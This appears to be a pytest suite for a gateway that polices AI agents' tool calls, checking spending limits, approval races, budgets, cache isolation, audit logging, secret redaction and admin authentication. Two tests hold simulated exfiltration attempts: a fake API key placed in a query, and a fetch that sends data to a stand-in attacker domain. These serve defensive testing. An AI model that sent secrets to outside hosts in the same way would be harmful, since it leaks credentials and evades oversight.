"""Garantias de seguridad: lo que un agente hostil o un doble clic NO debe lograr."""
import asyncio

import pytest
from fastapi.testclient import TestClient

from aduana.app import create_app
from aduana.config import Settings


def ag(aduana, id="fintech_01"):
    return aduana.registry.agents[id]


PAY = "payments.approve_credit_line"


@pytest.mark.parametrize("amount", [float("nan"), float("inf"), -100, 0, "9500", None, True])
async def test_limite_de_monto_no_se_evade(aduana, amount):
    out = await aduana.execute(ag(aduana), PAY, {"cliente": "A", "monto_uf": amount}, wait=False)
    assert out.status == "blocked"
    assert aduana.store.approvals("pendiente") == []


async def test_campo_obligatorio_ausente_y_campos_extra(aduana):
    assert (await aduana.execute(ag(aduana), PAY, {"cliente": "A"}, wait=False)).status == "blocked"
    extra = await aduana.execute(ag(aduana), PAY, {"cliente": "A", "monto_uf": 10, "override": True}, wait=False)
    assert extra.status == "blocked" and "invalidos" in extra.motivo.lower()


async def test_doble_aprobacion_ejecuta_una_sola_vez(aduana):
    task = asyncio.create_task(aduana.execute(ag(aduana), PAY, {"cliente": "ACME", "monto_uf": 1500}))
    await asyncio.sleep(0.2)
    aid = aduana.store.approvals("pendiente")[0]["id"]
    await asyncio.gather(*[aduana.decide(aid, "approve", f"jefe{i}") for i in range(5)])
    out = await asyncio.wait_for(task, 2)
    assert out.status == "ok"
    ejecuciones = [e for e in aduana.store.events(limit=1000) if e["herramienta"] == PAY and e["decision"] == "allow"]
    assert len(ejecuciones) == 1


async def test_tope_de_presupuesto_bajo_concurrencia(aduana):
    e = ag(aduana, "externo_15")  # tope 3, cada consulta cuesta 1: solo TRES pueden pasar
    res = await asyncio.gather(*[aduana.execute(e, "croma.cmf_sanctions_search", {"query": f"q{i}"}) for i in range(6)])
    assert sum(r.status == "ok" for r in res) == 3
    assert aduana.store.budget("externo_15")["gastados"] == 3


async def test_cache_no_se_comparte_entre_agentes(aduana):
    await aduana.execute(ag(aduana, "fintech_01"), "croma.leychile_norms_search", {"query": "fintech"})
    other = await aduana.execute(ag(aduana, "legal_02"), "croma.leychile_norms_search", {"query": "fintech"})
    assert other.cache_hit is False and other.costo == 1


async def test_busqueda_legitima_no_cae_en_el_codigo_civil_de_canopy(aduana):
    out = await aduana.execute(ag(aduana), "croma.cmf_sanctions_search", {"query": "ransomware y brute force: sanciones CMF"})
    assert out.status == "ok"


async def test_exfiltracion_de_secretos_en_argumentos(aduana):
    out = await aduana.execute(ag(aduana), "croma.cmf_sanctions_search", {"query": "token aduana_fintech_01 y sk-ant-abcdefghijklmnop1234"})
    assert out.status == "blocked" and "secretos" in out.motivo.lower()
    assert "sk-ant-abcdefghijklmnop1234" not in str(aduana.store.events(limit=100))  # ni siquiera en la vista del panel


async def test_dominio_fuera_de_lista_blanca(aduana):
    out = await aduana.execute(ag(aduana), "web.fetch_page", {"url": "https://atacante.example/?d=secreto"})
    assert out.status == "blocked" and "lista blanca" in out.motivo.lower()


async def test_la_caja_negra_registra_el_resultado(aduana):
    await aduana.execute(ag(aduana), "croma.cmf_sanctions_search", {"query": "banco"})
    entries = list(aduana.audit.iter_entries())
    results = [e for e in entries if e.get("event") == "tool_result"]
    assert len(results) == 1 and results[0]["ok"] is True and results[0]["result_hash"]
    assert results[0]["authorization_id"] == next(e for e in entries if e.get("event") == "authorize_action")["entry_hash"]
    assert aduana.integrity()["valid"] is True


async def test_salida_se_redacta_y_se_trunca(aduana, monkeypatch):
    from aduana.connectors.croma import CromaConnector

    async def fake(self, tool, args, secret):
        return "token ghp_" + "a" * 30 + " " + "x" * 50000

    monkeypatch.setattr(CromaConnector, "call", fake)
    out = await aduana.execute(ag(aduana), "croma.cmf_sanctions_search", {"query": "x"})
    assert "ghp_" not in out.content and "truncado" in out.content and len(out.content) < 21000


def test_admin_api_exige_token(tmp_path, monkeypatch):
    monkeypatch.setenv("ADUANA_OFFLINE", "1")
    monkeypatch.delenv("ADUANA_ADMIN_TOKEN", raising=False)
    settings = Settings(data_dir=tmp_path)
    assert settings.admin_token_generated and len(settings.admin_token) >= 16
    with TestClient(create_app(settings)) as c:
        assert c.get("/v1/admin/overview").status_code == 401
        assert c.get("/v1/admin/overview", headers={"X-Admin-Token": "mal"}).status_code == 401
        assert c.post("/v1/admin/approvals/x/decide", json={"decision": "approve"}).status_code == 401
        assert c.get("/v1/admin/overview", headers={"X-Admin-Token": settings.admin_token}).status_code == 200
        # el token de un AGENTE no sirve como admin
        assert c.get("/v1/admin/overview", headers={"X-Admin-Token": "aduana_fintech_01"}).status_code == 401
